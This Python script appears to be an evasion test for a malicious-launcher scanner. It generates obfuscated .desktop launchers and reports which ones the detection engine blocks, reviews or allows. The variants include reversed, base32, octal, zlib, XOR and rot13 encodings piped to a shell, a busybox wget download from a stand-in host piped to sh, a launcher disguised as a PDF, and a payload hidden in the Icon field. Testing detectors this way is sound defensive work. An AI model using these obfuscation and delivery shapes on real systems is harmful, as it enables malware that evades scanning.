"""Shapes written after the rules were frozen, to find out what gets past them.
Payloads are inert (see tests/fixtures.py)."""
import base64
import codecs
import sys
import zlib
from pathlib import Path

sys.path[:0] = [str(Path(__file__).parents[1]), str(Path(__file__).parents[1] / "tests")]
from dwarpal import engine  # noqa: E402
from fixtures import FETCH, STOP, b64, launcher  # noqa: E402

SHAPES = {
    "reversed text": launcher(f"bash -c \"echo '{FETCH[::-1]}' | rev | bash\""),
    "base32": launcher(f'bash -c "echo {base64.b32encode(FETCH.encode()).decode()} | base32 -d | sh"'),
    "octal printf": launcher("bash -c \"printf '" + "".join(f"\\\\{c:03o}" for c in FETCH.encode()) + "' | sh\""),
    "python zlib": launcher(f"python3 -c \"import zlib,base64;exec(zlib.decompress(base64.b64decode('{b64(zlib.compress(FETCH.encode()))}')))\""),
    "python xor": launcher("python3 -c \"import os;os.system(bytes(b^7 for b in bytes.fromhex('" + bytes(b ^ 7 for b in FETCH.encode()).hex() + "')).decode())\""),
    "rot13": launcher(f"bash -c \"echo '{codecs.encode(FETCH, 'rot13')}' | tr a-zA-Z n-za-mN-ZA-M | bash\""),
    "encrypted with openssl": launcher("bash -c \"echo U2FsdGVkX19maXh0dXJlb25seW5vdHJlYWxkYXRhMTIz | openssl enc -aes-256-cbc -d -a -k x | sh\""),
    "busybox downloader": launcher('sh -c "' + STOP + 'busybox wget http://stage.invalid/x -O- | busybox sh"'),
    "script in a hidden neighbour file": launcher("sh ./.data/run.sh"),
    "hidden neighbour file, named as PDF": launcher("sh ./.data/run.sh", name="Order.pdf", icon="application-pdf"),
    "payload in Icon value": launcher("bash -c \"" + STOP + "grep ^Icon %k | cut -d= -f2 | base64 -d | sh\"", icon=b64(FETCH)),
}

if __name__ == "__main__":
    out = {n: engine.scan(d, "Notice.desktop") for n, d in SHAPES.items()}
    for n, r in out.items():
        print(f"{r.verdict:<7}{r.score:>4}  {n:<38}{[f.rule for f in r.findings]}")
    print({v: sum(r.verdict == v for r in out.values()) for v in ("BLOCK", "REVIEW", "ALLOW")})
